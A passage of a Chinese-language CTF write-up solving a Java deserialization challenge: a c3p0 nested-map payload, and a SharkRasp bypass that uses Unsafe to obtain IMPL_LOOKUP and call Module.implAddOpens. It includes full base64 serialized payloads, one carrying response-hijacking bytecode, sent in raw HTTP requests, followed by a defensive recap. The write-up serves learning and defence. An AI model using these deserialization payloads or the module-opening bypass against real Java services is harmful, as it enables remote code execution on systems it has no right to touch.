- 这个字段在 `readObject` 里由 `C3P0ImplUtils.parseUserOverridesAsString(getUserOverridesAsString())` 填充。

而 `parseUserOverridesAsString` 的实现是：

```java
String s = userOverridesAsString;                      // "HexAsciiSerializedMap:<hex>;"
byte[] b = ByteUtils.fromHexAscii(
        s.substring("HexAsciiSerializedMap".length() + 1, s.length() - 1));
return (Map) new ObjectInputStream(new ByteArrayInputStream(b)).readObject();
```

两个细节：

1. 前缀必须是 `HexAsciiSerializedMap:`；
2. **末尾必须多带一个字符**（源码里 `s.length() - 1` 把它切掉），惯例写 `;`。少写这个分号，`fromHexAscii` 会拿到奇数长度的串，抛
   `java.lang.NumberFormatException: Hex ascii must be exactly two digits per byte`
   （`com.mchange.lang.ByteUtils.fromHexAscii(ByteUtils.java:93)`），然后被包成
   `java.beans.PropertyVetoException: Failed to parse stringified userOverrides.`，`userOverrides` 保持 `null`，链子断掉。

所以 payload 是"Map 套 Map"：

```java
HashMap<String, String> inner = new HashMap<>();
inner.put("word", "c3p0#PoolBackedDataSource");

Class<?> wc = Class.forName("com.mchange.v2.c3p0.WrapperConnectionPoolDataSource");
Object ds = wc.getDeclaredConstructor().newInstance();
wc.getMethod("setUserOverridesAsString", String.class)
  .invoke(ds, "HexAsciiSerializedMap:" + hex(ser(inner)) + ";");
// 直接序列化这个实例，2233 字节
```

本地往返验证（`ObjectInputStream` 读回后）：

```
obj  = com.mchange.v2.c3p0.WrapperConnectionPoolDataSource
map  = {word=c3p0#PoolBackedDataSource}
match= true
submit= the hidden door is open
```

提交：

```http
POST /random/ HTTP/1.1
Host: 110.42.47.164:32005
Content-Type: application/x-www-form-urlencoded
Content-Length: 2996
Connection: close

b64=rO0ABXNyADNjb20ubWNoYW5nZS52Mi5jM3AwLldyYXBwZXJDb25uZWN0aW9uUG9vbERhdGFTb3VyY2WdphdVtpU%2BAgIAAkwAEGNvbm5lY3Rpb25UZXN0ZXJ0ACZMY29tL21jaGFuZ2UvdjIvYzNwMC9Db25uZWN0aW9uVGVzdGVyO0wADXVzZXJPdmVycmlkZXN0AA9MamF2YS91dGlsL01hcDt4cgA8Y29tLm1jaGFuZ2UudjIuYzNwMC5pbXBsLldyYXBwZXJDb25uZWN0aW9uUG9vbERhdGFTb3VyY2VCYXNlAAAAAAAAAAEDACdJABBhY3F1aXJlSW5jcmVtZW50SQAUYWNxdWlyZVJldHJ5QXR0ZW1wdHNJABFhY3F1aXJlUmV0cnlEZWxheVoAEWF1dG9Db21taXRPbkNsb3NlWgAYYnJlYWtBZnRlckFjcXVpcmVGYWlsdXJlSQAPY2hlY2tvdXRUaW1lb3V0WgAkZGVidWdVbnJldHVybmVkQ29ubmVjdGlvblN0YWNrVHJhY2VzWgAhZm9yY2VJZ25vcmVVbnJlc29sdmVkVHJhbnNhY3Rpb25zWgAYZm9yY2VTeW5jaHJvbm91c0NoZWNraW5zSQAYaWRsZUNvbm5lY3Rpb25UZXN0UGVyaW9kSQAPaW5pdGlhbFBvb2xTaXplSQAZbWF4QWRtaW5pc3RyYXRpdmVUYXNrVGltZUkAEG1heENvbm5lY3Rpb25BZ2VJAAttYXhJZGxlVGltZUkAHG1heElkbGVUaW1lRXhjZXNzQ29ubmVjdGlvbnNJAAttYXhQb29sU2l6ZUkADW1heFN0YXRlbWVudHNJABptYXhTdGF0ZW1lbnRzUGVyQ29ubmVjdGlvbkkAC21pblBvb2xTaXplWgAXcHJpdmlsZWdlU3Bhd25lZFRocmVhZHNJAA1wcm9wZXJ0eUN5Y2xlSQAlc3RhdGVtZW50Q2FjaGVOdW1EZWZlcnJlZENsb3NlVGhyZWFkc1oAF3Rlc3RDb25uZWN0aW9uT25DaGVja2luWgAYdGVzdENvbm5lY3Rpb25PbkNoZWNrb3V0SQAbdW5yZXR1cm5lZENvbm5lY3Rpb25UaW1lb3V0WgAgdXNlc1RyYWRpdGlvbmFsUmVmbGVjdGl2ZVByb3hpZXNMABJhdXRvbWF0aWNUZXN0VGFibGV0ABJMamF2YS9sYW5nL1N0cmluZztMAB1jb25uZWN0aW9uQ3VzdG9taXplckNsYXNzTmFtZXEAfgAETAAZY29ubmVjdGlvblRlc3RlckNsYXNzTmFtZXEAfgAETAAYY29udGV4dENsYXNzTG9hZGVyU291cmNlcQB%2BAARMABRmYWN0b3J5Q2xhc3NMb2NhdGlvbnEAfgAETAANaWRlbnRpdHlUb2tlbnEAfgAETAAQbmVzdGVkRGF0YVNvdXJjZXQAFkxqYXZheC9zcWwvRGF0YVNvdXJjZTtMABdvdmVycmlkZURlZmF1bHRQYXNzd29yZHEAfgAETAATb3ZlcnJpZGVEZWZhdWx0VXNlcnEAfgAETAADcGNzdAAiTGphdmEvYmVhbnMvUHJvcGVydHlDaGFuZ2VTdXBwb3J0O0wAEnByZWZlcnJlZFRlc3RRdWVyeXEAfgAETAAVdXNlck92ZXJyaWRlc0FzU3RyaW5ncQB%2BAARMAAN2Y3N0ACJMamF2YS9iZWFucy9WZXRvYWJsZUNoYW5nZVN1cHBvcnQ7eHB3DwABAAAAAwAAAB4AAAPoAHB3BQAAAAAAcHQAMGNvbS5tY2hhbmdlLnYyLmMzcDAuaW1wbC5EZWZhdWx0Q29ubmVjdGlvblRlc3RlcnQABmNhbGxlcncBAHB3AgAAdAAfMnZ4MWVrYmwxdXhkNXRrMWJtanEwaHw3MDdmNzA1MncoAAAAAAAAAAMAAAAAAAAAAAAAAAAAAAAAAAAADwAAAAAAAAAAAAAAA3BwcHB3DwAAAAAAAAAAAAAAAAAAAHQBAUhleEFzY2lpU2VyaWFsaXplZE1hcDphY2VkMDAwNTczNzIwMDExNmE2MTc2NjEyZTc1NzQ2OTZjMmU0ODYxNzM2ODRkNjE3MDA1MDdkYWMxYzMxNjYwZDEwMzAwMDI0NjAwMGE2YzZmNjE2NDQ2NjE2Mzc0NmY3MjQ5MDAwOTc0Njg3MjY1NzM2ODZmNmM2NDc4NzAzZjQwMDAwMDAwMDAwMDBjNzcwODAwMDAwMDEwMDAwMDAwMDE3NDAwMDQ3NzZmNzI2NDc0MDAxOTYzMzM3MDMwMjM1MDZmNmY2YzQyNjE2MzZiNjU2NDQ0NjE3NDYxNTM2Zjc1NzI2MzY1Nzg7dwEAeHNyADBjb20ubWNoYW5nZS52Mi5jM3AwLmltcGwuRGVmYXVsdENvbm5lY3Rpb25UZXN0ZXK51jOxXA4NFAIAAUwAE3F1ZXJ5bGVzc1Rlc3RSdW5uZXJ0AEZMY29tL21jaGFuZ2UvdjIvYzNwMC9pbXBsL0RlZmF1bHRDb25uZWN0aW9uVGVzdGVyJFF1ZXJ5bGVzc1Rlc3RSdW5uZXI7eHIALGNvbS5tY2hhbmdlLnYyLmMzcDAuQWJzdHJhY3RDb25uZWN0aW9uVGVzdGVybJiZRBbAPdoCAAB4cHNyADJjb20ubWNoYW5nZS52Mi5jM3AwLmltcGwuRGVmYXVsdENvbm5lY3Rpb25UZXN0ZXIkM5IcLIUqRK%2F6AgAAeHBzcgAlamF2YS51dGlsLkNvbGxlY3Rpb25zJFVubW9kaWZpYWJsZU1hcPGlqP509QdCAgABTAABbXEAfgACeHBzcgARamF2YS51dGlsLkhhc2hNYXAFB9rBwxZg0QMAAkYACmxvYWRGYWN0b3JJAAl0aHJlc2hvbGR4cD9AAAAAAAAMdwgAAAAQAAAAAXQABHdvcmR0ABljM3AwI1Bvb2xCYWNrZWREYXRhU291cmNleA%3D%3D
```

```http
HTTP/1.1 303 See Other
Location: /
Content-Length: 0
Server: Jetty(11.0.24)
```

---

## 0x07 第三本：`/reflect/` —— 绕过 SharkRasp 的模块封锁

`reflect.jar` 的入口比前两本都薄：

```java
// ctf.blueshark.book.ReflectBook
protected void doPost(HttpServletRequest req, HttpServletResponse resp) {
    ModuleGate.examine(body(req));       // 不管结果，都回 303
    resp.setStatus(303);
    resp.setHeader("Location", "/");
}

// ctf.blueshark.book.ModuleGate
public static final String INSCRIPTION = "IMPL_LOOKUP#staticFieldOffset";
public static final String TARGET  = "jdk.internal.access.SharedSecrets";
public static final String METHOD  = "getJavaLangAccess";

public static String examine(byte[] raw) {
    if (raw == null || raw.length < 4 || raw.length > 20000) return "need a payload";
    ObjectInputStream in = new ObjectInputStream(new ByteArrayInputStream(raw));
    if (!(in.readObject() instanceof Carrier)) return "not a Carrier";

    try {
        Class<?> secrets = Class.forName(TARGET);
        Method method   = secrets.getMethod(METHOD, new Class[0]);
        method.setAccessible(true);                       // ← 这里在 Java 21 上必然失败
        Object access = method.invoke(null, new Object[0]);
        if (access == null) return "still closed";
        return Shell.submit("reflect", INSCRIPTION.getBytes(UTF_8));
    } catch (Throwable th) {
        return "still closed";
    }
}
```

顺序很关键：**先 `readObject`（我们的 `Carrier` 在这里执行），再 `setAccessible` + `invoke`**。也就是说，`open()` 里做的任何事，都在 `ModuleGate.examine` 的 `try` 块之前完成——我们有机会在它调用之前把模块打开。

直接跑会失败：

```
java.lang.reflect.InaccessibleObjectException: Unable to make public static
jdk.internal.access.JavaLangAccess jdk.internal.access.SharedSecrets.getJavaLangAccess()
accessible: module java.base does not "exports jdk.internal.access" to unnamed module
```

### 拦路虎：SharkRasp

`*-rasp.jar` 是个 java agent，用 ASM 给 19 个类插桩：

```
java/lang/ProcessBuilder, java/lang/ProcessImpl, java/lang/UNIXProcess, java/lang/Runtime,
java/lang/reflect/Method, java/lang/reflect/Field, java/lang/invoke/MethodHandles$Lookup,
java/io/FileOutputStream, java/io/FileInputStream, java/io/FileWriter,
java/io/RandomAccessFile, java/nio/file/Files, sun/nio/fs/UnixChannelFactory,
java/net/Socket, java/net/URL, java/net/URLClassLoader,
javax/script/ScriptEngineManager, jdk/internal/misc/Unsafe, sun/misc/Unsafe
```

插桩点在 `Method#invoke`、`Field#get/set`、`Files.*` 这些方法的开头，调 `SharkRasp.check(receiver, what)`：

```java
public static void check(Object receiver, String what) {
    if (trusted()) return;                                  // ① 全栈白名单
    if (inBookThree() && moduleTool(receiver, what)) { }    // ② 特定工具放行
    else throw new SecurityException("shark-rasp: text only, refused " + what);
}

private static boolean trusted() {
    for (StackTraceElement f : Thread.currentThread().getStackTrace()) {
        String n = f.getClassName();
        if (!n.startsWith("java.") && !n.startsWith("jdk.") && !n.startsWith("sun.")
         && !n.startsWith("com.sun.") && !n.startsWith("org.eclipse.jetty.")
         && !n.startsWith("jakarta.") && !n.startsWith("ctf.blueshark.")) return false;
    }
    return true;
}

private static boolean inBookThree() {
    for (StackTraceElement f : Thread.currentThread().getStackTrace())
        if ("ctf.blueshark.book.ModuleGate".equals(f.getClassName())
         && "examine".equals(f.getMethodName())) return true;
    return false;
}

private static boolean moduleTool(Object receiver, String what) {
    if (receiver instanceof Method) {
        Method m = (Method) receiver;
        String owner = m.getDeclaringClass().getName();
        if (!ModuleGate.TARGET.equals(owner) || !ModuleGate.METHOD.equals(m.getName()))
            return "java.lang.invoke.MethodHandles$Lookup".equals(owner)
                || "sun.misc.Unsafe".equals(owner);
        HIT.set(TRUE);                       // 门闩：记下"确实调到了 SharedSecrets"
        return true;
    }
    if (!(receiver instanceof Field))
        return "sun/misc/Unsafe#getObject".equals(what)
            || "java/lang/invoke/MethodHandles$Lookup#findVirtual".equals(what);
    Field f = (Field) receiver;
    return "sun.misc.Unsafe".equals(f.getDeclaringClass().getName())
        && "theUnsafe".equals(f.getName());
}
```

`trusted()` 决定了我们写什么类都躲不开：**只要栈上有一帧的类名不是那 7 个前缀，白名单立刻失效**。`Carrier.name()` 强制我们把 payload 类放在默认包（不能带 `ctf.blueshark.` 前缀），所以 `trusted()` 必然返回 `false`。

于是只剩第二条路：**`inBookThree()` 为真**（我们确实在 `ModuleGate.examine` 的调用栈里）+ **`moduleTool()` 放行**。`moduleTool` 开了三扇门，正好够用：

| 调用 | `receiver` / `what` | 是否放行 |
| --- | --- | --- |
| `Unsafe.theUnsafe` 的 `Field.get(null)` | `Field` = `sun.misc.Unsafe#theUnsafe` | ✅ |
| `Unsafe.getObject(base, off)` | `what` = `"sun/misc/Unsafe#getObject"` | ✅ |
| `SharedSecrets.getJavaLangAccess()` 的 `Method.invoke` | `Method` owner=TARGET, name=METHOD | ✅（顺便置 `HIT`） |

而 `Module.implAddOpens` 的 `Method.invoke` **不**在白名单里（owner 是 `java.lang.Module`），所以不能用 `Method.invoke` 去开模块，必须走 `MethodHandle`。

### 完整 bypass

思路：`Unsafe` 读出 `MethodHandles.Lookup.IMPL_LOOKUP`（完全信任的 Lookup），用它 `unreflect` 出 `Module.implAddOpens(String, Module)`，然后把 `jdk.internal.access` 打开给两个模块——`ModuleGate` 所在的 AppClassLoader 模块，**以及我们自己（`Carrier$Loader` 定义出来的 unnamed module）**：

```java
public static void open() {
    Class<?> gate = Class.forName("ctf.blueshark.book.ModuleGate");
    Class<?> uc   = Class.forName("sun.misc.Unsafe");

    Field uf = uc.getDeclaredField("theUnsafe");
    uf.setAccessible(true);                      // Field#setAccessible → moduleTool 放行
    Object unsafe = uf.get(null);                // ← 不 setAccessible 会 IllegalAccessException

    Field implF = Class.forName("java.lang.invoke.MethodHandles$Lookup")
                       .getDeclaredField("IMPL_LOOKUP");
    Object base = uc.getMethod("staticFieldBase", Field.class).invoke(unsafe, implF);
    long   off  = ((Long) uc.getMethod("staticFieldOffset", Field.class)
                       .invoke(unsafe, implF)).longValue();
    Object implLookup = uc.getMethod("getObject", Object.class, long.class)
                          .invoke(unsafe, base, Long.valueOf(off));

    Method addOpens = Module.class.getDeclaredMethod("implAddOpens", String.class, Module.class);
    // 注意：不要对 addOpens 调 setAccessible —— 会 InaccessibleObjectException
    MethodHandle mh = (MethodHandle) implLookup.getClass()
                          .getMethod("unreflect", Method.class)
                          .invoke(implLookup, addOpens);

    Module bm = Class.forName("jdk.internal.access.SharedSecrets").getModule();
    mh.invokeWithArguments(Arrays.asList(bm, "jdk.internal.access", gate.getModule()));
    mh.invokeWithArguments(Arrays.asList(bm, "jdk.internal.access", K.class.getModule()));
}
```

四个坑，踩一遍才知道为什么要这么写：

1. **`uf.get(null)` 前必须 `setAccessible(true)`**
   `java.lang.IllegalAccessException: class K cannot access a member of class sun.misc.Unsafe (in module jdk.unsupported) with modifiers "private static final"`

2. **`implAddOpens` 不能 `setAccessible`**
   `java.lang.reflect.InaccessibleObjectException: Unable to make void java.lang.Module.implAddOpens(java.lang.String,java.lang.Module) accessible: module java.base does not "opens java.lang" to unnamed module @588f880`
   —— 所以只能走 `MethodHandle`，不能走 `Method.invoke`。

3. **`invokeWithArguments` 的参数要整体传 List，不能把 receiver 塞进 `Object[]`**
   写成 `mh.invokeWithArguments(new Object[]{bm, "jdk.internal.access", m})` 会得到
   `java.lang.invoke.WrongMethodTypeException: cannot convert MethodHandle(Module,String,Module)void to (Object,Object)Object`
   正确写法是 `Arrays.asList(bm, "jdk.internal.access", m)`，第一个元素就是 receiver。

4. **必须打开两个模块**
   只给 `gate.getModule()` 开，`ModuleGate` 自己的 `setAccessible` 能过了，但我们这个类是 `Carrier$Loader` 定义出来的，属于**另一个 unnamed module**，再访问 `jdk.internal.access` 依旧：
   `InaccessibleObjectException: ... module java.base does not "exports jdk.internal.access" to unnamed module @9644ca3`
   所以 `gate.getModule()` 和 `K.class.getModule()` 都要 `addOpens`。

做完这一步，`ModuleGate.examine` 里的 `setAccessible(true)` + `invoke` 就成功了，`access != null`，走到

```java
return Shell.submit("reflect", INSCRIPTION.getBytes(UTF_8));
```

### 提交

payload 是 `Carrier` + 上面这个类的字节码。生成方式和取 `latch.jar` 里的 `Carrier` 拼装：

```java
Class<?> carrier = new URLClassLoader(new URL[]{new File("latch.jar").toURI().toURL()})
                       .loadClass("ctf.blueshark.book.Carrier");
Object c = carrier.getDeclaredConstructor(byte[].class)
                  .newInstance((Object) Files.readAllBytes(Path.of("K.class")));
ObjectOutputStream oos = new ObjectOutputStream(bout);
oos.writeObject(c);
// 5628 字符 base64
```

```http
POST /reflect/ HTTP/1.1
Host: 110.42.47.164:32005
Content-Type: application/x-www-form-urlencoded
Content-Length: 5648
Connection: close

b64=rO0ABXNyABpjdGYuYmx1ZXNoYXJrLmJvb2suQ2FycmllcgAAAAAAAAABAgABWwAEY29kZXQAAltCeHB1cgACW0Ks8xf4BghU4AIAAHhwAAAQK8r%2Bur4AAAA3ANkKAAIAAwcABAwABQAGAQAQamF2YS9sYW5nL09iamVjdAEABjxpbml0PgEAAygpVggACAEAJ29yZy5lY2xpcHNlLmpldHR5LnNlcnZlci5IdHRwQ29ubmVjdGlvbgoACgALBwAMDAANAA4BAA9qYXZhL2xhbmcvQ2xhc3MBAAdmb3JOYW1lAQAlKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL0NsYXNzOwgAEAEAFGdldEN1cnJlbnRDb25uZWN0aW9uCgAKABIMABMAFAEACWdldE1ldGhvZAEAQChMamF2YS9sYW5nL1N0cmluZztbTGphdmEvbGFuZy9DbGFzczspTGphdmEvbGFuZy9yZWZsZWN0L01ldGhvZDsKABYAFwcAGAwAGQAaAQAYamF2YS9sYW5nL3JlZmxlY3QvTWV0aG9kAQAGaW52b2tlAQA5KExqYXZhL2xhbmcvT2JqZWN0O1tMamF2YS9sYW5nL09iamVjdDspTGphdmEvbGFuZy9PYmplY3Q7CgACABwMAB0AHgEACGdldENsYXNzAQATKClMamF2YS9sYW5nL0NsYXNzOwgAIAEADmdldEh0dHBDaGFubmVsCAAiAQALZ2V0UmVzcG9uc2UIACQBAAlzZXRTdGF0dXMJACYAJwcAKAwAKQAqAQARamF2YS9sYW5nL0ludGVnZXIBAARUWVBFAQARTGphdmEvbGFuZy9DbGFzczsKACYALAwALQAuAQAHdmFsdWVPZgEAFihJKUxqYXZhL2xhbmcvSW50ZWdlcjsIADABAA5zZXRDb250ZW50VHlwZQcAMgEAEGphdmEvbGFuZy9TdHJpbmcIADQBABh0ZXh0L3BsYWluO2NoYXJzZXQ9dXRmLTgIADYBAAlnZXRXcml0ZXIIADgBAAVwcmludAgAOgEABWZsdXNoBwA8AQATamF2YS9sYW5nL1Rocm93YWJsZQgAPgEABXN0YXJ0CABAAQAdY3RmLmJsdWVzaGFyay5ib29rLk1vZHVsZUdhdGUIAEIBAA9zdW4ubWlzYy5VbnNhZmUIAEQBAAl0aGVVbnNhZmUKAAoARgwARwBIAQAQZ2V0RGVjbGFyZWRGaWVsZAEALShMamF2YS9sYW5nL1N0cmluZzspTGphdmEvbGFuZy9yZWZsZWN0L0ZpZWxkOwoASgBLBwBMDABNAE4BABdqYXZhL2xhbmcvcmVmbGVjdC9GaWVsZAEADXNldEFjY2Vzc2libGUBAAQoWilWCgBKAFAMAFEAUgEAA2dldAEAJihMamF2YS9sYW5nL09iamVjdDspTGphdmEvbGFuZy9PYmplY3Q7CABUAQAlamF2YS5sYW5nLmludm9rZS5NZXRob2RIYW5kbGVzJExvb2t1cAgAVgEAC0lNUExfTE9PS1VQCABYAQAPc3RhdGljRmllbGRCYXNlCABaAQARc3RhdGljRmllbGRPZmZzZXQHAFwBAA5qYXZhL2xhbmcvTG9uZwoAWwBeDABfAGABAAlsb25nVmFsdWUBAAMoKUoIAGIBAAlnZXRPYmplY3QJAFsAJwoAWwBlDAAtAGYBABMoSilMamF2YS9sYW5nL0xvbmc7BwBoAQAQamF2YS9sYW5nL01vZHVsZQgAagEADGltcGxBZGRPcGVucwoACgBsDABtABQBABFnZXREZWNsYXJlZE1ldGhvZAgAbwEACXVucmVmbGVjdAcAcQEAHWphdmEvbGFuZy9pbnZva2UvTWV0aG9kSGFuZGxlCABzAQAhamRrLmludGVybmFsLmFjY2Vzcy5TaGFyZWRTZWNyZXRzCgAKAHUMAHYAdwEACWdldE1vZHVsZQEAFCgpTGphdmEvbGFuZy9Nb2R1bGU7CAB5AQATamRrLmludGVybmFsLmFjY2VzcwoAewB8BwB9DAB%2BAH8BABBqYXZhL3V0aWwvQXJyYXlzAQAGYXNMaXN0AQAlKFtMamF2YS9sYW5nL09iamVjdDspTGphdmEvdXRpbC9MaXN0OwoAcACBDACCAIMBABNpbnZva2VXaXRoQXJndW1lbnRzAQAkKExqYXZhL3V0aWwvTGlzdDspTGphdmEvbGFuZy9PYmplY3Q7BwCFAQABSwgAhwEABm9wZW5lZAoAiQCKBwCLDACMAI0BABBqYXZhL3V0aWwvQmFzZTY0AQAOZ2V0TWltZURlY29kZXIBABwoKUxqYXZhL3V0aWwvQmFzZTY0JERlY29kZXI7CACPAQGYck8wQUJYTnlBQnBqZEdZdVlteDFaWE5vWVhKckxtSnZiMnN1UTJGeWNtbGxjZ0FBQUFBQUFBQUJBZ0FCV3dBRVkyOWtaWFFBQWx0Q2VIQjFjZ0FDVzBLczh4ZjRCZ2hVNEFJQUFIaHdBQUFBM3NyK3VyNEFBQUEzQUE0S0FBSUFBd2NBQkF3QUJRQUdBUUFRYW1GMllTOXNZVzVuTDA5aWFtVmpkQUVBQmp4cGJtbDBQZ0VBQXlncFZnY0FDQUVBQVU0QkFBUkRiMlJsQVFBUFRHbHVaVTUxYldKbGNsUmhZbXhsQVFBRWIzQmxiZ0VBQ2xOdmRYSmpaVVpwYkdVQkFBWk9MbXBoZG1FQUlRQUhBQUlBQUFBQUFBSUFBUUFGQUFZQUFRQUpBQUFBSFFBQkFBRUFBQUFGS3JjQUFiRUFBQUFCQUFvQUFBQUdBQUVBQUFBQkFBa0FDd0FHQUFFQUNRQUFBQmtBQUFBQUFBQUFBYkVBQUFBQkFBb0FBQUFHQUFFQUFBQUJBQUVBREFBQUFBSUFEUT09CgCRAJIHAJMMAJQAlQEAGGphdmEvdXRpbC9CYXNlNjQkRGVjb2RlcgEABmRlY29kZQEAFihMamF2YS9sYW5nL1N0cmluZzspW0IIAJcBAAdleGFtaW5lBwCZAQACW0IKADEAmwwALQCcAQAmKExqYXZhL2xhbmcvT2JqZWN0OylMamF2YS9sYW5nL1N0cmluZzsSAAAAngwAnwCgAQAXbWFrZUNvbmNhdFdpdGhDb25zdGFudHMBACYoTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvU3RyaW5nOwkAhACiDACjAKQBAAJzYgEAGUxqYXZhL2xhbmcvU3RyaW5nQnVpbGRlcjsIAKYBAANPSyAKAKgAqQcAqgwAqwCsAQAXamF2YS9sYW5nL1N0cmluZ0J1aWxkZXIBAAZhcHBlbmQBAC0oTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvU3RyaW5nQnVpbGRlcjsIAK4BAAVGQUlMQAgAsAEAASAKAAoAsgwAswC0AQAHZ2V0TmFtZQEAFCgpTGphdmEvbGFuZy9TdHJpbmc7CAC2AQACOiAKADsAuAwAuQC0AQAKZ2V0TWVzc2FnZQoAqAC7DAC8ALQBAAh0b1N0cmluZwoAhAC%2BDAC%2FAMABAANvdXQBABUoTGphdmEvbGFuZy9TdHJpbmc7KVYKAKgAAwEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBAA1TdGFja01hcFRhYmxlAQAEb3BlbgEACDxjbGluaXQ%2BAQAKU291cmNlRmlsZQEABksuamF2YQEAEEJvb3RzdHJhcE1ldGhvZHMIAMsBAAlleGFtaW5lPQEPBgDNCgDOAM8HANAMAJ8A0QEAJGphdmEvbGFuZy9pbnZva2UvU3RyaW5nQ29uY2F0RmFjdG9yeQEAmChMamF2YS9sYW5nL2ludm9rZS9NZXRob2RIYW5kbGVzJExvb2t1cDtMamF2YS9sYW5nL1N0cmluZztMamF2YS9sYW5nL2ludm9rZS9NZXRob2RUeXBlO0xqYXZhL2xhbmcvU3RyaW5nO1tMamF2YS9sYW5nL09iamVjdDspTGphdmEvbGFuZy9pbnZva2UvQ2FsbFNpdGU7AQAMSW5uZXJDbGFzc2VzAQAHRGVjb2RlcgcA1QEAJWphdmEvbGFuZy9pbnZva2UvTWV0aG9kSGFuZGxlcyRMb29rdXAHANcBAB5qYXZhL2xhbmcvaW52b2tlL01ldGhvZEhhbmRsZXMBAAZMb29rdXAAIQCEAAIAAAABAAgAowCkAAAABAABAAUABgABAMIAAAAdAAEAAQAAAAUqtwABsQAAAAEAwwAAAAYAAQAAAAUACAC%2FAMAAAQDCAAABMAAGAAUAAADdEge4AAkSDwO9AAq2ABEBA70AArYAFUwrtgAbEh8DvQAKtgARKwO9AAK2ABVNLLYAGxIhA70ACrYAESwDvQACtgAVTi22ABsSIwS9AApZA7IAJVO2ABEtBL0AAlkDEQDIuAArU7YAFVcttgAbEi8EvQAKWQMSMVO2ABEtBL0AAlkDEjNTtgAVVy22ABsSNQO9AAq2ABEtA70AArYAFToEGQS2ABsSNwS9AApZAxIxU7YAERkEBL0AAlkDKlO2ABVXGQS2ABsSOQO9AAq2ABEZBAO9AAK2ABVXpwAETLEAAQAAANgA2wA7AAIAwwAAACoACgAAAAkAFwAKAC0ACwBDAAwAaAANAIgADgCfAA8AwAAQANgAEQDcABIAxAAAAAkAAvcA2wcAOwAACQDFAAYAAQDCAAACMgAHAA8AAAGcEj1LEj%2B4AAlMEkG4AAlNLBJDtgBFTi0EtgBJLQG2AE86BBJTuAAJElW2AEU6BSwSVwS9AApZAxJKU7YAERkEBL0AAlkDGQVTtgAVOgYsElkEvQAKWQMSSlO2ABEZBAS9AAJZAxkFU7YAFcAAW7YAXTcHLBJhBb0AClkDEgJTWQSyAGNTtgARGQQFvQACWQMZBlNZBBYHuABkU7YAFToJEmcSaQW9AApZAxIxU1kEEmdTtgBrOgoZCbYAGxJuBL0AClkDEhZTtgARGQkEvQACWQMZClO2ABXAAHA6CxJyuAAJtgB0OgwZCwa9AAJZAxkMU1kEEnhTWQUrtgB0U7gAerYAgFcZCwa9AAJZAxkMU1kEEnhTWQUShLYAdFO4AHq2AIBXEoZLuACIEo62AJA6DSsSlgS9AApZAxKYU7YAEQEEvQACWQMZDVO2ABU6DhkOuACaugCdAABLsgChEqW2AKcqtgCnV6cALEyyAKESrbYApyq2AKcSr7YApyu2ABu2ALG2AKcStbYApyu2ALe2AKdXsgChtgC6uAC9sQABAAMBZgFpADsAAgDDAAAAZgAZAAAAFAADABYACQAXAA8AGAAWABkAGwAaACIAGwAuABwATQAdAHIAHgCfAB8AtgAgANwAIQDmACIBBAAjASMAJAEmACYBMAAnAU4AKAFZACkBZgAsAWkAKgFqACsBkgAtAZsALgDEAAAAEAAC%2FwFpAAEHADEAAQcAOygACADGAAYAAQDCAAAAIwACAAAAAAALuwCoWbcAwbMAobEAAAABAMMAAAAGAAEAAAAGAAMAxwAAAAIAyADJAAAACAABAMwAAQDKANIAAAASAAIAkQCJANMACQDUANYA2AAZ
```

这一本**能看见回显**（payload 里带了 `HttpConnection` 劫持，把 `examine` 的返回值打了出来）：

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 34
Server: Jetty(11.0.24)

OK examine=the hidden door is open
```

`examine=the hidden door is open` 就是 `Shell.submit` 的返回值，说明 `jdk.internal.access` 已经被打开、`SharedSecrets.getJavaLangAccess()` 调用成功、铭文也已交给 lobby。

---

## 0x08 收网

```http
GET /progress HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 23

cc=1 random=1 reflect=1
```

```http
GET /door HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 4

open
```

```http
GET / HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Content-Length: 4508

...
    <a class="tome cc got" href="/cc/">
      <span class="leaf right"><em>已收下</em></span>
    <a class="tome random got" href="/random/">
      <span class="leaf right"><em>已收下</em></span>
    <a class="tome reflect got" href="/reflect/">
      <span class="leaf right"><em>已收下</em></span>
  <div class="door open"><code>ISCTF{023869801e2a9c00ec05f8be86db9ef6}</code></div>
```

**flag：`ISCTF{023869801e2a9c00ec05f8be86db9ef6}`**

---

## 0x09 复盘

三本书看起来是三道独立的题，其实共用一套骨架：

```
用户 POST b64
   → 书容器反序列化（cc 带黑名单 / random 无防护 / reflect 用 Carrier 自定义类加载）
   → 书自己的"验收"（cc: instanceof ShelfNote / random: getUserOverrides().get("word") / reflect: 反射开 SharedSecrets）
   → Shell.submit(book, 铭文)
   → lobby /offer 字符串比对
   → 三本齐亮 → /door 输出 flag
```

三个值得记的点：

1. **反序列化防御不能只堆黑名单**。`cc` 的黑名单 13 条正则把 CC1/CC3/CC6、xalan、beanutils 全堵了，却没堵住"业务类自己就是 gadget"——`ShelfNote` 实现了 `Serializable`，构造时就带着铭文，`readObject` 什么都不做，黑名单自然无从下手。黑名单天生是"漏一补一"，白名单才是边界。

2. **`Carrier` 这种"反序列化即 defineClass"是任意代码执行**。校验只做了 `CAFEBABE` 和"类名在默认包、纯字母数字"两件事，挡不住任何有意义的攻击——限制包名反而让攻击者更容易躲开 `ctf.` 前缀的 RASP 白名单。真正的防线应该是"不接受字节码"，而不是"给字节码加壳"。

3. **RASP 的白名单一旦依赖"调用栈前缀"，就能被模块系统绕过**。`SharkRasp.trusted()` 只做类名前缀匹配，`inBookThree()` 只做栈帧匹配；`moduleTool()` 为了放行"业务自己要用的反射"开了三个口子（`Unsafe.theUnsafe`、`Unsafe.getObject`、`SharedSecrets.getJavaLangAccess`）。这三个口子串起来就是一条完整的 `Unsafe → IMPL_LOOKUP → implAddOpens → 全模块开放` 链——RASP 放行的每一个"业务必需"，都变成了攻击者的垫脚石。而且插桩只覆盖了 19 个类，`Class.forName`、`Module.implAddOpens`、`MethodHandles` 全都是敞开的。

---

## 附录：payload 一览

| 文件 | 大小 | 作用 |
| --- | --- | --- |
| `p_cc_gadget.b64` | 123 B | `ShelfNote` 实例序列化 |
